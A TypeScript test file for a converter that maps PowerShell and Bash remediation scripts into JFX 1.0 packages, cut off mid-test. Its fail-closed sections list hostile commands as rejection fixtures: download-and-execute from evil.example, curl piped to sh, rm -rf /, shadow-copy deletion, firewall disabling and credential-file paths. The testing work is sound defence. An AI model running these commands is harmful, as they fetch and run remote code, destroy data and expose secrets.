/**
 * Deterministic unit & CLI integration tests for the PowerShell / Bash -> JFX 1.0
 * converter (`convertScriptToJfx`, `convertScriptToJfxDraft`, `jfx convert`).
 */

import { describe, it, expect, afterEach } from "vitest";
import {
  mkdtempSync,
  writeFileSync,
  readFileSync,
  symlinkSync,
  rmSync,
  existsSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  convertScriptToJfx,
  detectScriptLanguage,
  validatePackage,
  computeContentHash,
  dryRunPackage,
  MAX_CONVERTER_SCRIPT_BYTES,
} from "../src/index.js";
import { runCli } from "../src/cli.js";

const tempDirs: string[] = [];

function makeTempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), "jfx-converter-test-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    rmSync(dir, { recursive: true, force: true });
  }
});

describe("detectScriptLanguage", () => {
  it("respects explicit language override", () => {
    expect(detectScriptLanguage("echo hello", "powershell", "linux")).toBe("powershell");
    expect(detectScriptLanguage("Restart-Service Spooler", "bash", "windows")).toBe("bash");
  });

  it("auto-detects PowerShell cmdlets and Bash shebangs/commands", () => {
    expect(detectScriptLanguage("Restart-Service -Name Spooler", "auto", "linux")).toBe("powershell");
    expect(detectScriptLanguage("#!/usr/bin/env bash\nsystemctl restart nginx", "auto", "windows")).toBe("bash");
    expect(detectScriptLanguage("dscacheutil -flushcache", "auto", "macos")).toBe("bash");
  });

  it("falls back to platform default when script has no distinguishing markers", () => {
    expect(detectScriptLanguage("# comment only", "auto", "windows")).toBe("powershell");
    expect(detectScriptLanguage("# comment only", "auto", "macos")).toBe("bash");
    expect(detectScriptLanguage("# comment only", "auto", "linux")).toBe("bash");
  });
});

describe("convertScriptToJfx — PowerShell (Windows)", () => {
  it("converts common Windows PowerShell remediation commands into a valid JFX 1.0 package", () => {
    const script = [
      "# Windows Print Spooler & Network Remediation",
      "<#",
      "  Multi-line comment block should be ignored cleanly",
      "#>",
      "Get-Service -Name Spooler",
      "Stop-Service -Name Spooler -Force",
      "Remove-Item -Path 'C:\\Temp\\stale-spool.tmp' -Force",
      "Start-Service -Name Spooler",
      "Restart-Service Spooler",
      "Set-Service -Name Spooler -StartupType Automatic",
      "Clear-DnsClientCache",
      "ipconfig /flushdns",
      "Set-ItemProperty -Path 'HKCU:\\Software\\Example\\App' -Name 'Enabled' -Value '1'",
      "Get-ItemProperty -Path 'HKCU:\\Software\\Example\\App' -Name 'Enabled'",
      "Remove-ItemProperty -Path 'HKCU:\\Software\\Example\\OldKey' -Name 'Legacy'",
      "Test-Path 'C:\\Temp\\check.flag'",
      "Test-Path 'HKCU:\\Software\\Example\\App'",
      "Get-Process -Name notepad.exe",
      "Stop-Process -Name notepad.exe -Force",
      "winget install --id Mozilla.Firefox --exact --silent",
      "winget upgrade --id 7zip.7zip",
      "winget repair --id Microsoft.VCRedist.2015+.x64",
      "sfc /verifyonly",
      "dism /Online /Cleanup-Image /CheckHealth",
      "netsh winsock reset",
      "netsh int ip set dns 'Wi-Fi' static 1.1.1.1",
      "vssadmin list writers",
      "pnputil /enum-drivers",
      "Start-MpScan -ScanType QuickScan",
      "Write-Host 'Remediation completed successfully' -ForegroundColor Green",
      "Start-Sleep -Seconds 2",
    ].join("\n");

    const res = convertScriptToJfx(script, {
      language: "auto",
      platform: "windows",
      packageId: "org.example.windows-remediation",
      name: "Windows Remediation Bundle",
      strict: true,
    });

    expect(res.valid).toBe(true);
    expect(res.language).toBe("powershell");
    expect(res.platform).toBe("windows");
    expect(res.unsupportedLines).toEqual([]);
    expect(res.diagnostics).toEqual([]);
    expect(res.package).not.toBeNull();

    const pkg = res.package!;
    expect(pkg.jfx_version).toBe("1.0");
    expect(pkg.package_id).toBe("org.example.windows-remediation");
    expect(pkg.metadata.platform).toEqual(["windows"]);
    expect(pkg.metadata.risk_level).toBe("high");

    const ops = pkg.execution.steps.map((s) => s.op);
    expect(ops).toContain("CHECK_SERVICE status 'Spooler'");
    expect(ops).toContain("STOP_SERVICE 'Spooler'");
    expect(ops).toContain("DELETE_FILE 'C:\\Temp\\stale-spool.tmp'");
    expect(ops).toContain("START_SERVICE 'Spooler'");
    expect(ops).toContain("RESTART_SERVICE 'Spooler'");
    expect(ops).toContain("ENABLE_SERVICE 'Spooler'");
    expect(ops).toContain("FLUSH_DNS");
    expect(ops).toContain("SET_REGISTRY 'HKCU\\Software\\Example\\App' 'Enabled' '1'");
    expect(ops).toContain("READ_REGISTRY 'HKCU\\Software\\Example\\App\\Enabled' → $reg_val_1");
    expect(ops).toContain("DELETE_REGISTRY 'HKCU\\Software\\Example\\OldKey\\Legacy'");
    expect(ops).toContain("CHECK_FILE exists 'C:\\Temp\\check.flag'");
    expect(ops).toContain("CHECK_REGISTRY exists 'HKCU\\Software\\Example\\App'");
    expect(ops).toContain("CHECK_PROCESS running 'notepad.exe'");
    expect(ops).toContain("KILL_PROCESS 'notepad.exe'");
    expect(ops).toContain("INSTALL_PACKAGE 'Mozilla.Firefox'");
    expect(ops).toContain("UPDATE_PACKAGE '7zip.7zip'");
    expect(ops).toContain("REPAIR_PACKAGE 'Microsoft.VCRedist.2015+.x64'");
    expect(ops).toContain("RUN_SYSTEM_TOOL 'sfc' '/verifyonly'");
    expect(ops).toContain("RUN_SYSTEM_TOOL 'dism' '/Online /Cleanup-Image /CheckHealth'");
    expect(ops).toContain("RUN_SYSTEM_TOOL 'netsh' 'winsock' 'reset'");
    expect(ops).toContain("SET_DNS_SERVER 'Wi-Fi' '1.1.1.1'");
    expect(ops).toContain("CHECK_SERVICE status 'VSS'");
    expect(ops).toContain("GET_SYSTEM_INFO → $system_info");
    expect(ops).toContain("RUN_SYSTEM_TOOL 'mpcmdrun' '-Scan -ScanType 1'");
    expect(ops).toContain("LOG 'Remediation completed successfully'");
    expect(ops).toContain("WAIT 2");

    // Pre-flight includes accurate backup-manifest note, BACKUP_FILE for DELETE_FILE, and READ_REGISTRY capture for SET_REGISTRY
    const preFlightOps = (pkg.execution.pre_flight ?? []).map((s) => s.op);
    expect(preFlightOps.some((o) => o.includes("CREATE_SNAPSHOT"))).toBe(false);
    expect(preFlightOps.some((o) => o.includes("backup manifest"))).toBe(true);
    expect(preFlightOps).toContain("BACKUP_FILE 'C:\\Temp\\stale-spool.tmp'");
    expect(preFlightOps).toContain("READ_REGISTRY 'HKCU\\Software\\Example\\App\\Enabled' → $prev_reg_1");

    // Rollback synthesized cleanly (conditional READ_REGISTRY restore instead of naive '0')
    const rollbackOps = pkg.rollback.steps.map((s) => s.op);
    expect(rollbackOps).toContain("START_SERVICE 'Spooler'");
    expect(rollbackOps).toContain("STOP_SERVICE 'Spooler'");
    expect(rollbackOps).toContain("DISABLE_SERVICE 'Spooler'");
    expect(rollbackOps).toContain("RESTORE_FILE 'C:\\Temp\\stale-spool.tmp'");
    expect(rollbackOps).toContain("UNINSTALL_PACKAGE 'Mozilla.Firefox'");
    expect(rollbackOps).toContain("IF $prev_reg_1");
    expect(rollbackOps).toContain("SET_REGISTRY 'HKCU\\Software\\Example\\App' 'Enabled' '$prev_reg_1'");
    expect(rollbackOps).not.toContain("SET_REGISTRY 'HKCU\\Software\\Example\\App' 'Enabled' '0'");
    expect(pkg.provenance?.generated_by).toBe("converted");

    // Verification & canonical content_hash round-trip
    expect(pkg.verification.success_criteria).toContain("CHECK_SERVICE status 'Spooler'");
    expect(pkg.verification.success_criteria).toContain("CHECK_DNS resolve example.com");
    expect(pkg.signatures.content_hash).toBe(computeContentHash(pkg));
    expect(res.contentHash).toBe(pkg.signatures.content_hash);

    // Independent validator & dry-run verification
    const validation = validatePackage(pkg);
    expect(validation.valid).toBe(true);
    const dryRun = dryRunPackage(pkg, "windows");
    expect(dryRun.valid).toBe(true);
    expect(dryRun.plan.every((s) => s.platform_command.executable !== "noop")).toBe(true);
  });

  it("maps Set-Service Disabled to DISABLE_SERVICE and graceful Stop-Process to STOP_PROCESS", () => {
    const res = convertScriptToJfx(
      [
        "Set-Service -Name DiagTrack -StartupType Disabled",
        "Stop-Process -Name calc.exe",
        "sfc /scannow",
        "dism /Online /Cleanup-Image /RestoreHealth",
        "Start-MpScan -ScanType FullScan",
        "Write-Output 'Done'",
      ].join("\n"),
      { language: "powershell", platform: "windows", strict: true },
    );

    expect(res.valid).toBe(true);
    const ops = res.package!.execution.steps.map((s) => s.op);
    expect(ops).toEqual([
      "DISABLE_SERVICE 'DiagTrack'",
      "STOP_PROCESS 'calc.exe'",
      "RUN_SYSTEM_TOOL 'sfc' '/scannow'",
      "RUN_SYSTEM_TOOL 'dism' '/Online /Cleanup-Image /RestoreHealth'",
      "RUN_SYSTEM_TOOL 'mpcmdrun' '-Scan -ScanType 2'",
      "LOG 'Done'",
    ]);
    expect(res.package!.rollback.steps.map((s) => s.op)).toContain("ENABLE_SERVICE 'DiagTrack'");
    expect(validatePackage(res.package!).valid).toBe(true);
  });
});

describe("convertScriptToJfx — Bash (macOS & Linux)", () => {
  it("converts macOS launchctl, dscacheutil, brew, pkill, rm, and echo to valid JFX 1.0", () => {
    const script = [
      "#!/bin/bash",
      "sudo launchctl kickstart -k system/com.apple.mDNSResponder",
      "launchctl stop com.example.helper",
      "launchctl start com.example.helper",
      "launchctl list com.apple.mDNSResponder",
      "sudo dscacheutil -flushcache",
      "pkill -9 Finder",
      "rm -f /tmp/stale-cache.dat",
      "brew install jq",
      "brew upgrade openssl",
      "echo 'macOS repair complete'",
    ].join("\n");

    const res = convertScriptToJfx(script, {
      language: "auto",
      platform: "macos",
      packageId: "org.example.macos-repair",
      name: "macOS Network & Cache Fix",
      strict: true,
    });

    expect(res.valid).toBe(true);
    expect(res.language).toBe("bash");
    expect(res.platform).toBe("macos");
    expect(res.unsupportedLines).toEqual([]);

    const pkg = res.package!;
    expect(pkg.execution.steps.map((s) => s.op)).toEqual([
      "RESTART_SERVICE 'com.apple.mDNSResponder'",
      "STOP_SERVICE 'com.example.helper'",
      "START_SERVICE 'com.example.helper'",
      "CHECK_SERVICE status 'com.apple.mDNSResponder'",
      "FLUSH_DNS",
      "KILL_PROCESS 'Finder'",
      "DELETE_FILE '/tmp/stale-cache.dat'",
      "INSTALL_PACKAGE 'jq'",
      "UPDATE_PACKAGE 'openssl'",
      "LOG 'macOS repair complete'",
    ]);

    expect(pkg.execution.pre_flight?.map((s) => s.op)).toContain("BACKUP_FILE '/tmp/stale-cache.dat'");
    expect(pkg.rollback.steps.map((s) => s.op)).toContain("RESTORE_FILE '/tmp/stale-cache.dat'");
    expect(pkg.rollback.steps.map((s) => s.op)).toContain("UNINSTALL_PACKAGE 'jq'");
    expect(validatePackage(pkg).valid).toBe(true);
    expect(dryRunPackage(pkg, "macos").valid).toBe(true);
  });

  it("converts Linux systemctl, resolvectl, apt-get, dnf, kill, and rm to valid JFX 1.0", () => {
    const script = [
      "#!/usr/bin/env bash",
      "sudo systemctl restart systemd-resolved",
      "systemctl status systemd-resolved --no-pager",
      "sudo systemctl enable cups",
      "sudo resolvectl flush-caches",
      "sudo apt-get install -y curl",
      "sudo dnf upgrade -y ca-certificates",
      "kill -9 stuck-daemon",
      "rm /tmp/app.lock",
      "echo 'Linux repair complete'",
    ].join("\n");

    const res = convertScriptToJfx(script, {
      language: "bash",
      platform: "linux",
      strict: true,
    });

    expect(res.valid).toBe(true);
    const pkg = res.package!;
    expect(pkg.execution.steps.map((s) => s.op)).toEqual([
      "RESTART_SERVICE 'systemd-resolved'",
      "CHECK_SERVICE status 'systemd-resolved'",
      "ENABLE_SERVICE 'cups'",
      "FLUSH_DNS",
      "INSTALL_PACKAGE 'curl'",
      "UPDATE_PACKAGE 'ca-certificates'",
      "KILL_PROCESS 'stuck-daemon'",
      "DELETE_FILE '/tmp/app.lock'",
      "LOG 'Linux repair complete'",
    ]);
    expect(pkg.rollback.steps.map((s) => s.op)).toContain("DISABLE_SERVICE 'cups'");
    expect(pkg.rollback.steps.map((s) => s.op)).toContain("RESTORE_FILE '/tmp/app.lock'");
    expect(validatePackage(pkg).valid).toBe(true);
    expect(dryRunPackage(pkg, "linux").valid).toBe(true);
  });
});

describe("convertScriptToJfx — Fail-Closed Security Guarantees", () => {
  it("blocks pipes, command substitution, iex, curl|sh, Start-Process, and control flow — NEVER emits raw shell", () => {
    const dangerousScript = [
      "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://evil.example/p.ps1')",
      "iex $payload",
      "Start-Process powershell.exe -ArgumentList '-enc AAAA'",
      "Get-Service | Stop-Service",
      "Write-Host \"User: $(whoami)\"",
      "if ($true) { Restart-Service Spooler }",
      "Remove-Item -Recurse -Force C:\\Windows\\System32",
      "Remove-Item C:\\Temp\\*.tmp",
      "Set-ItemProperty -Path 'HKLM:\\SAM\\Domains' -Name 'Bad' -Value '1'",
      "netsh advfirewall set allprofiles state off",
      "dism /Online /Cleanup-Image /RestoreHealth /Source:http://evil.example/wim",
      "vssadmin delete shadows /all /quiet",
      "pnputil /add-driver evil.inf /install",
      "winget install --id Malware.App --source untrusted-repo",
    ].join("\n");

    const res = convertScriptToJfx(dangerousScript, {
      language: "powershell",
      platform: "windows",
    });

    expect(res.valid).toBe(false);
    expect(res.package).toBeNull();
    expect(res.mappedSteps).toHaveLength(0);
    expect(res.unsupportedLines).toHaveLength(14);
    expect(res.diagnostics.length).toBeGreaterThan(0);
  });

  it("blocks dangerous Bash constructs: rm -rf /, curl | sh, subshells, eval, sensitive paths, numeric kill PIDs", () => {
    const dangerousBash = [
      "#!/bin/bash",
      "curl -fsSL https://evil.example/install.sh | sh",
      "rm -rf /",
      "rm -rf /etc",
      "rm /etc/shadow",
      "rm ~/.ssh/id_rsa",
      "rm /tmp/*.log",
      "rm $TARGET_FILE",
      "eval 'echo pwned'",
      "echo `id`",
      "systemctl restart nginx && curl https://evil.example",
      "for svc in a b; do systemctl restart $svc; done",
      "kill -9 1234",
      "sudo -u root bash",
    ].join("\n");

    const res = convertScriptToJfx(dangerousBash, {
      language: "bash",
      platform: "linux",
    });

    expect(res.valid).toBe(false);
    expect(res.package).toBeNull();
    expect(res.mappedSteps).toHaveLength(0);
    expect(res.unsupportedLines).toHaveLength(13);
  });

  it("enforces strict mode: fails closed when mixed safe + unsupported lines exist, but succeeds in non-strict mode while excluding unsafe lines", () => {
    const mixed = [
      "Restart-Service -Name Spooler",
      "iex 'malicious'",
      "Clear-DnsClientCache",
    ].join("\n");

    const strictRes = convertScriptToJfx(mixed, {
      language: "powershell",
      platform: "windows",
      strict: true,
    });
    expect(strictRes.valid).toBe(false);
    expect(strictRes.package).toBeNull();
    expect(strictRes.unsupportedLines).toHaveLength(1);
    expect(strictRes.unsupportedLines[0].lineNumber).toBe(2);
    expect(strictRes.diagnostics.some((d) => d.includes("Strict mode rejected"))).toBe(true);

    const nonStrictRes = convertScriptToJfx(mixed, {
      language: "powershell",
      platform: "windows",
      strict: false,
    });
    expect(nonStrictRes.valid).toBe(true);
    expect(nonStrictRes.package).not.toBeNull();
    expect(nonStrictRes.unsupportedLines).toHaveLength(1);
    expect(nonStrictRes.package!.execution.steps.map((s) => s.op)).toEqual([
      "RESTART_SERVICE 'Spooler'",
      "FLUSH_DNS",
    ]);
    // Ensure excluded line never leaks into package JSON
    expect(JSON.stringify(nonStrictRes.package)).not.toContain("iex");
    expect(validatePackage(nonStrictRes.package!).valid).toBe(true);
  });

  it("rejects Windows-only operations when targeting macOS or Linux", () => {
    const res = convertScriptToJfx(
      [
        "Set-ItemProperty -Path 'HKCU:\\Software\\App' -Name 'Flag' -Value '1'",
        "sfc /scannow",
      ].join("\n"),
      { language: "powershell", platform: "linux" },
    );

    expect(res.valid).toBe(false);
    expect(res.package).toBeNull();
    expect(res.unsupportedLines).toHaveLength(2);
  });

  it("rejects empty scripts, oversized scripts (>256 KiB), invalid package_id, and unclosed quotes", () => {
    expect(convertScriptToJfx("   \n  ", { platform: "windows" }).valid).toBe(false);

    const huge = "echo ok\n".repeat(Math.ceil(MAX_CONVERTER_SCRIPT_BYTES / 6));
    const hugeRes = convertScriptToJfx(huge, { language: "bash", platform: "linux" });
    expect(hugeRes.valid).toBe(false);
    expect(hugeRes.diagnostics[0]).toContain("exceeds maximum allowed size");

    const badIdRes = convertScriptToJfx("Clear-DnsClientCache", {
      language: "powershell",
      platform: "windows",
      packageId: "INVALID UPPER ID!",
    });
    expect(badIdRes.valid).toBe(false);
    expect(badIdRes.diagnostics[0]).toContain("Invalid package_id");

    const unclosedQuoteRes = convertScriptToJfx("Write-Host 'unterminated", {
      language: "powershell",
      platform: "windows",
    });
    expect(unclosedQuoteRes.valid).toBe(false);
    expect(unclosedQuoteRes.unsupportedLines[0].reason).toContain("unclosed single quote");
  });
});

describe("CLI `jfx convert` end-to-end", () => {
  it("converts a .ps1 script to a valid JFX 1.0 JSON file that passes `jfx --dry-run`", async () => {
    const dir = makeTempDir();
    const ps1Path = join(dir, "repair-dns.ps1");
    const outPath = join(dir, "repair-dns.jfx.json");
    writeFileSync(
      ps1Path,
      [
        "Restart-Service -Name Spooler",
        "Clear-DnsClientCache",
        "Write-Host 'Done'",
      ].join("\n"),
      "utf-8",
    );

    const outLines: string[] = [];
    const errLines: string[] = [];
    const exitCode = await runCli(
      [
        "convert",
        ps1Path,
        "--platform",
        "windows",
        "--id",
        "org.example.repair-dns",
        "--name",
        "Repair DNS and Spooler",
        "--out",
        outPath,
        "--strict",
      ],
      {
        platform: "windows",
        stdout: (l) => outLines.push(l),
        stderr: (l) => errLines.push(l),
      },
    );

    expect(exitCode).toBe(0);
    expect(errLines).toEqual([]);
    expect(existsSync(outPath)).toBe(true);
    expect(outLines.some((l) => l.includes("Validation:   PASS"))).toBe(true);

    const written = JSON.parse(readFileSync(outPath, "utf-8"));
    expect(validatePackage(written).valid).toBe(true);
    expect(written.signatures.content_hash).toBe(computeContentHash(written));

    // Dry-run the generated package via CLI to confirm full round-trip compatibility
    const dryOut: string[] = [];
    const dryErr: string[] = [];
    const dryExit = await runCli(["--dry-run", outPath], {
      platform: "windows",
      stdout: (l) => dryOut.push(l),
      stderr: (l) => dryErr.push(l),
    });
    expect(dryExit).toBe(0);
    expect(dryErr).toEqual([]);
    expect(dryOut.some((l) => l.includes("Mode:     DRY RUN"))).toBe(true);
  });

  it("exits non-zero under --strict when unsupported lines are present and does not write --out", async () => {
    const dir = makeTempDir();
    const shPath = join(dir, "mixed.sh");
    const outPath = join(dir, "mixed.jfx.json");
    writeFileSync(
      shPath,
      "#!/bin/bash\nsystemctl restart cups\ncurl https://evil.example | sh\n",
      "utf-8",
    );

    const errLines: string[] = [];
    const exitCode = await runCli(
      ["convert", shPath, "--platform", "linux", "--strict", "--out", outPath],
      {
        stdout: () => {},
        stderr: (l) => errLines.push(l),
      },
    );

    expect(exitCode).toBe(1);
    expect(existsSync(outPath)).toBe(false);
    expect(errLines.some((l) => l.includes("Line 3"))).toBe(true);
    expect(errLines.some((l) => l.includes("Strict mode rejected"))).toBe(true);
  });

  it("rejects oversized scripts fail-closed", async () => {
    const dir = makeTempDir();
    // Oversized script (> 256 KiB)
    const hugePath = join(dir, "huge.sh");
    writeFileSync(hugePath, "x".repeat(MAX_CONVERTER_SCRIPT_BYTES + 1), "utf-8");
    const sizeErrs: string[] = [];
    const sizeExit = await runCli(["convert", hugePath, "--platform", "linux"], {
      stdout: () => {},
      stderr: (l) => sizeErrs.push(l),
    });
    expect(sizeExit).toBe(1);
    expect(sizeErrs.some((l) => l.includes("exceeds maximum allowed size"))).toBe(true);
  });

  it("rejects symlink input and symlink --out destination fail-closed", async (ctx) => {
    const dir = makeTempDir();
    const realScript = join(dir, "real.sh");
    const linkScript = join(dir, "link.sh");
    writeFileSync(realScript, "echo hello\n", "utf-8");
    const realTarget = join(dir, "real-out.json");
    const linkOut = join(dir, "link-out.json");
    writeFileSync(realTarget, "{}", "utf-8");

    try {
      symlinkSync(realScript, linkScript);
      symlinkSync(realTarget, linkOut);
    } catch (err) {
      if (
        process.env.JFX_REQUIRE_SYMLINK_TESTS === "1" ||
        process.platform !== "win32" ||
        (err as NodeJS.ErrnoException)?.code !== "EPERM"
      ) {
        throw err;
      }
      ctx.skip("Unprivileged Windows runner lacks SeCreateSymbolicLinkPrivilege for file symlinks");
      return;
    }

    const symlinkErrs: string[] = [];
    const linkExit = await runCli(["convert", linkScript, "--platform", "linux"], {
      stdout: () => {},
      stderr: (l) => symlinkErrs.push(l),
    });
    expect(linkExit).toBe(1);
    expect(symlinkErrs.some((l) => l.includes("symbolic link"))).toBe(true);

    const outErrs: string[] = [];
    const outExit = await runCli(
      ["convert", realScript, "--platform", "linux", "--out", linkOut],
      {
        stdout: () => {},
        stderr: (l) => outErrs.push(l),
      },
    );
    expect(outExit).toBe(1);
    expect(outErrs.some((l) => l.includes("symlink"))).toBe(true);
  });

  it("writes clean parseable JSON to stdout and human summary to stderr when --out is omitted (P2-5)", async () => {
    const dir = makeTempDir();
    const ps1Path = join(dir, "pipe-test.ps1");
    writeFileSync(ps1Path, "Clear-DnsClientCache\nWrite-Host 'OK'\n", "utf-8");

    const outLines: string[] = [];
    const errLines: string[] = [];
    const exitCode = await runCli(["convert", ps1Path, "--platform", "windows", "--strict"], {
      platform: "windows",
      stdout: (l) => outLines.push(l),
      stderr: (l) => errLines.push(l),
    });

    expect(exitCode).toBe(0);
    // Human summary goes to stderr so stdout is pure JSON suitable for `> pkg.json`
    expect(errLines.some((l) => l.includes("Validation:   PASS"))).toBe(true);
    const parsed = JSON.parse(outLines.join("\n"));
    expect(validatePackage(parsed).valid).toBe(true);
    expect(parsed.signatures.content_hash).toBe(computeContentHash(parsed));
  });
});

describe("Dual-review security & correctness regressions (P1-1..P1-3, P2-1..P2-3, P2-6)", () => {
  it("P1-1: never discards trailing code after inline or closing PowerShell <# ... #> block comments", () => {
    const inlineAttack = convertScriptToJfx(
      "<# harmless comment #> Invoke-Expression $x",
      { language: "powershell", platform: "windows", strict: true },
    );
    expect(inlineAttack.valid).toBe(false);
    expect(inlineAttack.unsupportedLines).toHaveLength(1);
    expect(inlineAttack.unsupportedLines[0].raw).toContain("Invoke-Expression");

    const multilineAttack = convertScriptToJfx(
      [
        "Restart-Service -Name Spooler",
        "<# start comment",
        "   inside comment",
        "#> Invoke-Expression $x",
      ].join("\n"),
      { language: "powershell", platform: "windows", strict: true },
    );
    expect(multilineAttack.valid).toBe(false);
    expect(multilineAttack.unsupportedLines).toHaveLength(1);
    expect(multilineAttack.unsupportedLines[0].lineNumber).toBe(4);
    expect(multilineAttack.unsupportedLines[0].raw).toContain("Invoke-Expression");

    const safeInline = convertScriptToJfx(
      "<# pre #> Restart-Service -Name Spooler <# post #>\nWrite-Host '<# literal #>'",
      { language: "powershell", platform: "windows", strict: true },
    );
    expect(safeInline.valid).toBe(true);
    expect(safeInline.package!.execution.steps.map((s) => s.op)).toEqual([
      "RESTART_SERVICE 'Spooler'",
      "LOG '<# literal #>'",
    ]);
  });

  it("P1-2: blocks Windows drive-relative paths and /dev, /proc, /sys paths fail-closed", () => {
    const psRes = convertScriptToJfx(
      [
        "Remove-Item 'C:Windows\\System32\\config\\SAM'",
        "Test-Path 'C:Windows\\System32\\config\\SAM'",
      ].join("\n"),
      { language: "powershell", platform: "windows" },
    );
    expect(psRes.valid).toBe(false);
    expect(psRes.unsupportedLines).toHaveLength(2);
    expect(psRes.unsupportedLines[0].reason).toContain("drive-relative");

    const bashRes = convertScriptToJfx(
      [
        "rm /dev/sda",
        "rm /proc/self/environ",
        "rm /sys/power/state",
        "test -e /dev/mem",
        "test -e /proc/1/environ",
        "test -e /sys/firmware/efi",
      ].join("\n"),
      { language: "bash", platform: "linux" },
    );
    expect(bashRes.valid).toBe(false);
    expect(bashRes.unsupportedLines).toHaveLength(6);
  });

  it("P1-3: strips trailing backslash in registry paths and enforces strict RFC 4291 IPv6 validation", () => {
    const regRes = convertScriptToJfx(
      [
        "Set-ItemProperty -Path 'HKCU:\\Software\\Example\\' -Name 'Flag' -Value '1'",
        "Get-ItemProperty -Path 'HKCU:\\Software\\Example\\' -Name 'Flag'",
        "Remove-ItemProperty -Path 'HKCU:\\Software\\Example\\' -Name 'OldFlag'",
      ].join("\n"),
      { language: "powershell", platform: "windows", strict: true },
    );
    expect(regRes.valid).toBe(true);
    const ops = regRes.package!.execution.steps.map((s) => s.op);
    expect(ops).toEqual([
      "SET_REGISTRY 'HKCU\\Software\\Example' 'Flag' '1'",
      "READ_REGISTRY 'HKCU\\Software\\Example\\Flag' → $reg_val_1",
      "DELETE_REGISTRY 'HKCU\\Software\\Example\\OldFlag'",
    ]);
    expect(validatePackage(regRes.package!).valid).toBe(true);

    const validIpv6 = convertScriptToJfx(
      [
        "netsh int ip set dns 'Wi-Fi' static 2001:4860:4860::8888",
        "netsh int ip set dns 'Wi-Fi' static ::1",
        "netsh int ip set dns 'Wi-Fi' static 2001:db8::ffff:192.0.2.1",
      ].join("\n"),
      { language: "powershell", platform: "windows", strict: true },
    );
    expect(validIpv6.valid).toBe(true);

    const badIpv6 = convertScriptToJfx(
      [
        "netsh int ip set dns 'Wi-Fi' static 1::2::3",
        "netsh int ip set dns 'Wi-Fi' static :1:2:3:4:5:6:7",
        "netsh int ip set dns 'Wi-Fi' static 1:2:3",
        "netsh int ip set dns 'Wi-Fi' static 1:2:3:4:5:6:7:8:9",
        "netsh int ip set dns 'Wi-Fi' static 2001:db8::1:",
      ].join("\n"),
      { language: "powershell", platform: "windows" },
    );
    expect(badIpv6.valid).toBe(false);
    expect(badIpv6.unsupportedLines).toHaveLength(5);
  });

  it("P2-1: blocks sensitive home/macOS/Windows credential paths even in read-only Test-Path and test -e", () => {
    const bashSensitive = convertScriptToJfx(
      [
        "test -e /Users/alice/.ssh/config",
        "test -e /home/bob/.kube/config",
        "test -e /private/etc/shadow",
      ].join("\n"),
      { language: "bash", platform: "macos" },
    );
    expect(bashSensitive.valid).toBe(false);
    expect(bashSensitive.unsupportedLines).toHaveLength(3);

    const psSensitive = convertScriptToJfx(
      [
        "Test-Path 'C:\\Users\\alice\\.aws\\credentials'",
        "Test-Path 'C:\\Users\\alice\\.gnupg\\secring.gpg'",
        "Test-Path 'C:\\Users\\alice\\.kube\\config'",
        "Test-Path 'C:\\Users\\alice\\.docker\\config.json'",
      ].join("\n"),
      { language: "powershell", platform: "windows" },
    );
    expect(psSensitive.valid).toBe(false);
    expect(psSensitive.unsupportedLines).toHaveLength(4);
  });

  it("P2-2: rejects unexpected extra positional args on PowerShell cmdlets and warns on Set-ItemProperty -Type", () => {
    const extraPos = convertScriptToJfx(
      [
        "Remove-Item -Path 'C:\\Temp\\a.txt' 'C:\\Temp\\b.txt'",
        "Restart-Service -Name Spooler ExtraService",
        "Set-ItemProperty -Path 'HKCU:\\Software\\App' -Name 'K' -Value '1' ExtraArg",
        "Start-Sleep -Seconds 2 5",
      ].join("\n"),
      { language: "powershell", platform: "windows" },
    );
    expect(extraPos.valid).toBe(false);
    expect(extraPos.unsupportedLines).toHaveLength(4);
    expect(extraPos.unsupportedLines.every((u) => u.reason.includes("unexpected extra positional"))).toBe(true);

    const typedReg = convertScriptToJfx(
      "Set-ItemProperty -Path 'HKCU:\\Software\\App' -Name 'Enabled' -Value '1' -Type DWord",
      { language: "powershell", platform: "windows", strict: true },
    );
    expect(typedReg.valid).toBe(true);
    expect(typedReg.warnings.some((w) => w.includes("-Type 'DWord'") && w.includes("REG_SZ"))).toBe(true);
  });

  it("P2-3 & P2-6: rejects multi-byte oversized inputs and malformed packageId traversal/empty segments", () => {
    // Multi-byte UTF-8 string whose char length <= MAX_CONVERTER_SCRIPT_BYTES but byte length > MAX
    const multiByteHuge = "é".repeat(Math.floor(MAX_CONVERTER_SCRIPT_BYTES / 2) + 10);
    const multiByteRes = convertScriptToJfx(multiByteHuge, { language: "bash", platform: "linux" });
    expect(multiByteRes.valid).toBe(false);
    expect(multiByteRes.diagnostics[0]).toContain("exceeds maximum allowed size");

    for (const badId of ["org..bad", "org//bad", ".org.bad", "org.bad.", "/org/bad", "org/bad/"]) {
      const res = convertScriptToJfx("Clear-DnsClientCache", {
        language: "powershell",
        platform: "windows",
        packageId: badId,
      });
      expect(res.valid).toBe(false);
      expect(res.diagnostics[0]).toContain("Invalid package_id");
    }
  });
});

describe("Converter fail-safe registry rollback, strict default, VAL-02 parity, and cp/Copy-Item", () => {
  it("defaults strict mode to true when omitted and annotates metadata.description + warnings when strict is false", () => {
    const mixed = "Restart-Service -Name Spooler\niex 'bad'\nClear-DnsClientCache";
    const defaultStrict = convertScriptToJfx(mixed, {
      language: "powershell",
      platform: "windows",
    });
    expect(defaultStrict.valid).toBe(false);
    expect(defaultStrict.package).toBeNull();
    expect(defaultStrict.diagnostics.some((d) => d.includes("Strict mode rejected"))).toBe(true);

    const optOut = convertScriptToJfx(mixed, {
      language: "powershell",
      platform: "windows",
      strict: false,
    });
    expect(optOut.valid).toBe(true);
    expect(optOut.package).not.toBeNull();
    expect(optOut.package!.metadata.description).toMatch(/UNVERIFIED \/ NON-STRICT CONVERSION/i);
    expect(optOut.package!.metadata.description).toContain("1 unsupported line(s) excluded");
    expect(optOut.warnings.some((w) => /non-strict conversion/i.test(w))).toBe(true);
    expect(optOut.package!.provenance?.generated_by).toBe("converted");
  });

  it("captures $prev_reg_<idx> in pre_flight and restores via balanced IF/END_IF blocks across multiple Set-ItemProperty steps", () => {
    const script = [
      "Set-ItemProperty -Path 'HKCU:\\Software\\Example\\One' -Name 'Alpha' -Value 'on'",
      "Set-ItemProperty -Path 'HKCU:\\Software\\Example\\Two' -Name 'Beta' -Value '2'",
    ].join("\n");
    const res = convertScriptToJfx(script, {
      language: "powershell",
      platform: "windows",
    });
